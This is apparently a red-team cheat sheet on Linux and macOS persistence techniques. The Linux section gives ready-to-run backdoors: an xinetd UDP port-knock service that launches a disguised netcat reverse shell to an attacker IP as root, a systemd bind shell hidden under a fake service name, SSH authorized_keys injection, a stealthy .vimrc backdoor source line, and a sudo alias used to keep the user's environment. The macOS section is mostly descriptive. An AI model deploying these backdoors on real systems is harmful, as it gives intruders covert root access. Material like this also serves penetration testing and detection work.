# \*nix Persistence (Linux - MacOS)

# - [Linux](#id-*nixPersistence(LinuxMacOS)-Linux) - [Xinetd UDP Portknock backdoor](#id-*nixPersistence(LinuxMacOS)-XinetdUDPPortknockbackdoor) - [Systemd netcat bind shell](#id-*nixPersistence(LinuxMacOS)-Systemdnetcatbindshell) - [SSH Authorized Keys](#id-*nixPersistence(LinuxMacOS)-SSHAuthorizedKeys) - [Dotfiles](#id-*nixPersistence(LinuxMacOS)-Dotfiles) - [RC scripts](#id-*nixPersistence(LinuxMacOS)-RCscripts) - [Linux .bash\_profile and .bashrc](#id-*nixPersistence(LinuxMacOS)-Linux.bash_profileand.bashrc) - [Event Triggered Execution - Trap](#id-*nixPersistence(LinuxMacOS)-EventTriggeredExecution-Trap) - [MacOS](#id-*nixPersistence(LinuxMacOS)-MacOS) - [Re-opened Applications](#id-*nixPersistence(LinuxMacOS)-Re-openedApplications) - [Logon Script (Mac)](#id-*nixPersistence(LinuxMacOS)-LogonScript(Mac)) - [Startup Items](#id-*nixPersistence(LinuxMacOS)-StartupItems) - [Emond](#id-*nixPersistence(LinuxMacOS)-Emond) - [LC\_LOAD\_DYLIB Addition](#id-*nixPersistence(LinuxMacOS)-LC_LOAD_DYLIBAddition)

# Linux

### Xinetd UDP Portknock backdoor

Xinetd listens for incoming requests to ports we can define, and when a specific request is received, we can have it execute a command of our choosing.

1. Create custom xinetd service

   ```
   #!/bin/bash
   cp /bin/nc /bin/services-udp
   echo "service services-udp" >/etc/xinetd.d/services-udp
   echo "{" >> /etc/xinetd.d/services-udp
   echo " server = /bin/services-udp" >> /etc/xinetd.d/services-udp
   echo " server_args = <attacker_IP> <attacker_PORT> -e /bin/bash" >> /etc/xinetd.d/services-udp
   echo " protocol = udp" >> /etc/xinetd.d/services-udp
   echo " user = root" >> /etc/xinetd.d/services-udp
   echo " socket_type = dgram" >> /etc/xinetd.d/services-udp
   echo " wait = yes" >> /etc/xinetd.d/services-udp
   echo " flags = IPv4" >> /etc/xinetd.d/services-udp
   echo "}" >> /etc/xinetd.d/services-udp
   echo "services-udp 65534/udp # services-udp" >> /etc/services
   /etc/init.d/xinetd stop
   /etc/init.d/xinetd start
   ```
2. ```
   nc -nvlp 4444
   ```
3. For the final step, we will use a tool called hping3 to send a single UDP packet to port 65534 on the target host, at which point, our custom “services-udp” netcat binary will be triggered, and send us a reverse shell. The hping command we will use is:

   ```
   hping3 -2 -c 1 <target IP> -p 65534
   ```

### Systemd netcat bind shell

- On the target system, we’re again going to copy the /bin/nc executable, but this time to the /lib/systemd directory, and we’ll call it “systemd-service”:

  ```
  cp /bin/nc /lib/systemd/systemd-service 
  ```
- On the target, we’re going to create a file called /lib/systemd/system/systemd.service with the following contents:

  ```
  [Unit]
  Description = Systemd Service
  After = network.target
  [Service]
  ExecStart = /lib/systemd/systemd-service -lvp 56825 -e /bin/sh
  [Install]
  WantedBy = multi-user.target
  ```
- Enable service

  ```
  systemctl enable systemd.service
  systemctl start systemd.service
  ```

### SSH Authorized Keys

Adversaries may modify the SSH authorized\_keys file to maintain persistence on a victim host. Linux distributions and macOS commonly use key-based authentication to secure the authentication process of SSH sessions for remote management.

The authorized\_keys file in SSH specifies the SSH keys that can be used for logging into the user account for which the file is configured.

This file is usually found in the user's home directory under <user-home>/.ssh/authorized\_keys.

Users may edit the system’s SSH config file to modify the directives PubkeyAuthentication and RSAAuthentication to the value "yes" to ensure public key and RSA authentication are enabled.

The SSH config file is usually located under /etc/ssh/sshd\_config.

```
cat ~/.ssh/id_rsa.pub | (ssh user@victim "cat >> ~/.ssh/authorized_keys")
```

### Dotfiles

- .bash\_profile
- .bashrc (executes on new terminal window)
- /etc/bash.bashrc
- .vimrc || include other source files for stealth `:silent !source ~/.vimrunbackdoor`

In an assessment on an Ubuntu, Red Hat, or similar system, if the user runs VIM via sudo, our script being sourced will also run as root. Because of this, we will achieve root access without any extra effort. On a Debian or similar system that does not persist the user’s shell environment information when moving to a sudo context, we can add an alias573 to the user’s .bashrc file.

```
alias sudo="sudo -E"
```

### RC scripts

Adversaries may establish persistence by modifying RC scripts which are executed during a Unix-like system’s startup. These files allow system administrators to map and start custom services at startup for different run levels. RC scripts require root privileges to modify.

Adversaries can establish persistence by adding a malicious binary path or shell commands to rc.local, rc.common, and other RC scripts specific to the Unix-like distribution.

Upon reboot, the system executes the script's contents as root, resulting in persistence.

### Linux .bash\_profile and .bashrc

Adversaries may establish persistence by executing malicious content triggered by a user’s shell. ~/.bash\_profile and ~/.bashrc are shell scripts that contain shell commands.

These files are executed in a user's context when a new shell opens or when a user logs in so that their environment is set correctly.

### Event Triggered Execution - Trap

Adversaries may establish persistence by executing malicious content triggered by an interrupt signal. The trap command allows programs and shells to specify commands that will be executed upon receiving interrupt signals. A common situation is a script allowing for graceful termination and handling of common keyboard interrupts like ctrl+c and ctrl+d.

Adversaries can use this to register code to be executed when the shell encounters specific interrupts as a persistence mechanism. Trap commands are of the following format trap 'command list' signals where "command list" will be executed when "signals" are received.

# MacOS

### Re-opened Applications

Adversaries may modify plist files to automatically run an application when a user logs in. Starting in Mac OS X 10.7 (Lion), users can specify certain applications to be re-opened when a user logs into their machine after reboot. While this is usually done via a Graphical User Interface (GUI) on an app-by-app basis, there are property list files (plist) that contain this information as well located at `~/Library/Preferences/com.apple.loginwindow.plist` and `~/Library/Preferences/ByHost/com.apple.loginwindow.\* .plist`.

An adversary can modify one of these files directly to include a link to their malicious executable to provide a persistence mechanism each time the user reboots their machine. <https://www.virusbulletin.com/uploads/pdf/conference/vb2014/VB2014-Wardle.pdf>

### Logon Script (Mac)

Adversaries may use macOS logon scripts automatically executed at logon initialization to establish persistence. macOS allows logon scripts (known as login hooks) to be executed whenever a specific user logs into a system. A login hook tells Mac OS X to execute a certain script when a user logs in, but unlike Startup Items, a login hook executes as the elevated root user. (<https://support.apple.com/de-at/HT2420>)

Adversaries may use these login hooks to maintain persistence on a single system (<https://www.sentinelone.com/blog/how-malware-persists-on-macos/>). Access to login hook scripts may allow an adversary to insert additional malicious code. There can only be one login hook at a time though and depending on the access configuration of the hooks, either local credentials or an administrator account may be necessary.

### Startup Items

Adversaries may use startup items automatically executed at boot initialization to establish persistence. Startup items execute during the final phase of the boot process and contain shell scripts or other executable files along with configuration information used by the system to determine the execution order for all startup items. (<https://developer.apple.com/library/content/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/StartupItems.html>)

This is technically a deprecated technology (superseded by Launch Daemon, and thus the appropriate folder, `/Library/StartupItems` isn’t guaranteed to exist on the system by default, but does appear to exist by default on macOS Sierra. A startup item is a directory whose executable and configuration property list (plist), `StartupParameters.plist`, reside in the top-level directory.

An adversary can create the appropriate folders/files in the StartupItems directory to register their own persistence mechanism (<https://www.virusbulletin.com/uploads/pdf/conference/vb2014/VB2014-Wardle.pdf>). Additionally, since StartupItems run during the bootup phase of macOS, they will run as the elevated root user.

### Emond

Adversaries may gain persistence and elevate privileges by executing malicious content triggered by the Event Monitor Daemon (emond). Emond is a Launch Daemon that accepts events from various services, runs them through a simple rules engine, and takes action. The emond binary at `/sbin/emond` will load any rules from the `/etc/emond.d/rules/` directory and take action once an explicitly defined event takes place.

The rule files are in the plist format and define the name, event type, and action to take. Some examples of event types include system startup and user authentication. Examples of actions are to run a system command or send an email. The emond service will not launch if there is no file present in the QueueDirectories path `/private/var/db/emondClients`, specified in the Launch Daemon configuration file at`/System/Library/LaunchDaemons/com.apple.emond.plist`.

<https://www.xorrior.com/emond-persistence/>

<http://www.magnusviri.com/Mac/what-is-emond.html>

<https://www.sentinelone.com/blog/how-malware-persists-on-macos/>

Adversaries may abuse this service by writing a rule to execute commands when a defined event occurs, such as system start up or user authentication.

<https://www.xorrior.com/emond-persistence/>

<http://www.magnusviri.com/Mac/what-is-emond.html>)(<https://www.sentinelone.com/blog/how-malware-persists-on-macos/>

Adversaries may also be able to escalate privileges from administrator to root as the emond service is executed with root privileges by the Launch Daemon service.

### LC\_LOAD\_DYLIB Addition

Adversaries may establish persistence by executing malicious content triggered by the execution of tainted binaries. Mach-O binaries have a series of headers that are used to perform certain operations when a binary is loaded. The LC\_LOAD\_DYLIB header in a Mach-O binary tells macOS and OS X which dynamic libraries (dylibs) to load during execution time. These can be added ad-hoc to the compiled binary as long as adjustments are made to the rest of the fields and dependencies. (<https://www.blackhat.com/docs/us-15/materials/us-15-Wardle-Writing-Bad-A-Malware-For-OS-X.pdf>) There are tools available to perform these changes.

Adversaries may modify Mach-O binary headers to load and execute malicious dylibs every time the binary is executed. Although any changes will invalidate digital signatures on binaries because the binary is being modified, this can be remediated by simply removing the LC\_CODE\_SIGNATURE command from the binary so that the signature isn’t checked at load time. (<https://www.rsaconference.com/writable/presentations/file_upload/ht-r03-malware-persistence-on-os-x-yosemite_final.pdf>)